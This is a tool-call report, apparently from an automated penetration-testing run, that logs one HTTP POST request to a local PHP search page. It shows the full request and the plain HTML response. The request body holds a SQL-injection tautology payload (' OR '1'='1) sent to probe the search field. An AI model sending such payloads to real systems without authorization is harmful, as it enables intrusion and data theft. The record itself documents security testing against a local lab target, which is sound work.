# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: search_sqli_tautology_probe
- **Call ID**: 3Kujb3THmbrp3obAzUsGEEXXrdT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=article' OR '1'='1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (288 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 35
Content-Type: application/x-www-form-urlencoded

search=article%27+OR+%271%27%3D%271
[info] remote 127.0.0.1:8081 is open
[info] dns: 846ns, connect: 385.22µs, server: 18.984813ms, total: 19.944236ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:288] saved to /home/djx/yakit-projects/temp/http-request-2378117697.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-4252234141.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Tue, 15 Dec 2026 12:53:34 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
